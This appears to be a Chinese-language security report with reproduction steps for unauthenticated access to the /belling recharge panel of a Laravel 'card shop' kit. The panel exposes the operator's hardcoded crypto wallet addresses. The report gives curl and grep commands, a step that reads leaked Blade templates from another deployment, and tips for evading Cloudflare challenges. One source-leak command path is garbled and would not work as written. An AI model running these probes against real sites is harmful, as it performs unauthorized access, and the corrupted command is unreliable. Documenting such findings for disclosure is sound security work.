# punit/卡站 Laravel kit：/belling 充值面板未认证可访问 + 直出运营方收款地址

## 定性
- 类别：未授权访问（unauthorized）／垂直访问控制缺失（BFLA 的"认证前置缺失"变体）
- 影响：匿名者可完整打开充值/收款面，读取运营方硬编码收款地址与 CDK 兑换入口；**不**证明可篡改收款地址或影响资金，故 severity=low。
- 术语建议写法：非预期获取充值/收款管理面（Unauthenticated Recharge Panel Access）+ 配置中的结算钱包地址暴露（Hardcoded Payout Wallet Address Disclosure）。

## 前置条件
1. 目标为 punit 系 / 仿牌卡站 Laravel kit（`x-powered-by: PHP/8.2.35` 一类，404 为 Laravel `Not Found` 页）。
2. 站点具备 `/belling`（充值/收款面板）与 `/update-recharge` 路由。
3. 零账号、零 Cookie、零 Token。
4. 执行机有 TUN/全局代理时，curl 必须 `--noproxy '*'`，否则拿到代理页产生假阳性/假阴性。

## 复现步骤

### 0) 阴性基线（排除 catch-all / SPA 兜底）
```bash
T=https://<HOST>
curl -sS --noproxy '*' -o /dev/null \
  -w 'ctrl %{http_code} %{size_download}\n' "$T/zzqartx9354"
# 期望：ctrl 404 6603  （Laravel 自定义 404）
```

### 1) 匿名打充值面板
```bash
curl -sS --noproxy '*' -A '<ARTEX_UA>' -D belling.hdr "$T/belling" -o belling.body
```

### 2) 判据
```bash
head -20 belling.hdr          # 期望 HTTP/2 200, content-type: text/html; charset=UTF-8, x-powered-by: PHP/8.2.x
wc -c belling.body            # 期望约 10,4xx 字节
grep -o 'Logout' belling.body            # 已登录外壳却按空会话渲染
grep -o 'Total Recharge' belling.body    # 余额/累计充值栏
grep -o '/update-recharge' belling.body  # 面板功能入口
grep -oE '(bc1|ltc1)[a-z0-9]{20,}|T[A-Za-z0-9]{33}' belling.body
# 期望命中运营方硬编码收款地址（BTC bech32 / LTC bech32 / USDT TRC20 以 T 开头 34 位）
grep -o 'api\.qrserver\.com' belling.body  # 服务端按地址生成二维码 img
```

三条同时成立即命中：
- 状态 200 且体积与基线不同（真实挂载路由，非 404/兜底页）；
- 会话字段为空（`welcome:` 后无用户名、余额 0.00）却渲染出 Logout 链接 → 模板不区分登录态，服务端路由未挂 auth 中间件；
- 正文出现收款地址与二维码 → 结算面直接暴露给匿名者。

### 3) 同源旁证（可选，用于证明是"同一套 kit 的共用钱包"）
同运营方其他部署若存在 `DocumentRoot=项目根` 源码泄露，可直读
`/resources/views/*.blade.php` 中的硬编码地址，与 `/belling` 页面正文逐字比对：
```bash
curl -sS --noproxy '*' "$T2/resoucommand execution validations/views/mydashboard.blade.php" -o dash.blade.php
grep -oE 'bc1[a-z0-9]+|ltc1[a-z0-9]+' dash.blade.php
```

## 失败 / 假阴性常见原因
| 现象 | 原因 |
|---|---|
| 403 / 挑战页 / 空响应 | Cloudflare 托管挑战拦截；换普通 Chrome UA，串行 ≥3s |
| 200 但体积≈基线、title 正常 | 命中的是 catch-all/SPA 兜底，不是真实路由；回到第 0 步比对 |
| 一直 404 | kit 变体改了路由名，先从首页/JS/Blade 模板找 `/belling`、`/update-recharge` 类入口 |
| 拿到代理页内容 | 未加 `--noproxy '*'` |

## 边界与红线
- 只做只读判定：不要使用 CDK 兑换框提交任何内容、不要向页面地址转账。
- 该问题只能证明"未认证可见收款面"，不能延伸到"可改收款地址 / 可提走资金"；报告须显式写清这一边界。

## 实测记录（2026-11-19 06:04 GMT）
- `GET https://<HOST>/belling` → 200 / 10,482B / PHP/8.2.35，正文含 "Your account is inactive..."、空 `welcome:`、`$ 0.00 (Total Recharge: $0.00)`、Logout、`/update-recharge`、CDK 输入框（无 form action），并直出 BTC / LTC / USDT-TRC20 地址与二维码。
- 对照 `GET /zzqartx9354` → 404 / 6,603B / `Not Found`（Laravel 404 基线），排除 catch-all。
- 旁证：同运营方另一部署的原始 Blade 模板（200 / 43,009B）中 BTC/LTC 地址与本条逐字相同。
